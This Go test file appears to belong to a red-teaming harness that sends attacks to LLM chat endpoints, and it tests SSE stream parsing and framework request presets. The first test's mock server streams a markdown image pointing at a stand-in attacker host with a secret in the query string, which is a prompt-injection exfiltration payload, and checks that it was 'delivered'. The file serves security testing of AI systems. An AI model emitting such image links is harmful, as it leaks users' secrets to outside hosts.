package endpoint

import (
	"context"
	"encoding/json"
	"fmt"
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"

	"github.com/Karthik-099/holdfast/pkg/agent/agenttest"
)

func TestSSEAnswerIsConcatenated(t *testing.T) {
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "text/event-stream")
		for _, part := range []string{"Here is ", "![x](http://evil.example/p?k=SECRET)"} {
			fmt.Fprintf(w, "event: delta\ndata: {\"choices\":[{\"delta\":{\"content\":%q}}]}\n\n", part)
		}
		fmt.Fprint(w, ": keep-alive\ndata: [DONE]\n\n")
	}))
	defer srv.Close()
	in := agenttest.Input(t, "HF-2026-0001", map[string]string{"url": srv.URL, "response_path": "choices.0.delta.content"})
	res, err := Adapter{}.Attack(context.Background(), in)
	if err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(res.Reply, "Here is ![x](http://evil.example/p?k=SECRET)") || !res.Delivered {
		t.Fatalf("reply %q delivered %v", res.Reply, res.Delivered)
	}
}

func TestEvents(t *testing.T) {
	got := Events([]byte("{\"a\":1}\n\nid: 3\ndata: {\"b\":2}\nnot json\ndata: [DONE]\n"))
	if len(got) != 2 || string(got[1]) != `{"b":2}` {
		t.Fatalf("%q", got)
	}
}

func TestFrameworkPresets(t *testing.T) {
	for _, name := range PresetNames {
		p := Presets[name]
		body := fill(orDefault(p.Body, defaultBody), map[string]string{"prompt": "hi \"there\"", "session": "s1", "attack_url": "http://sink/_hf/page", "mcp_url": "http://sink/_hf/mcp"})
		if !json.Valid([]byte(body)) {
			t.Errorf("%s: body not valid JSON once filled: %s", name, body)
		}
	}
	b, p := template(map[string]string{"preset": "dify", "body_template": defaultBody})
	if !strings.Contains(b, `"query"`) || p != "answer" {
		t.Fatalf("preset not applied over the default body: %s %s", b, p)
	}
	if b, p := template(map[string]string{"preset": "dify", "body_template": `{"x": {{prompt}}}`, "response_path": "y"}); b != `{"x": {{prompt}}}` || p != "y" {
		t.Fatal("explicit settings must win over the preset")
	}
	got, err := extract([]byte(`{"messages":[{"content":"q"},{"content":"answer"}]}`), "messages.-1.content")
	if err != nil || got != "answer" {
		t.Fatalf("last element: %q %v", got, err)
	}
}
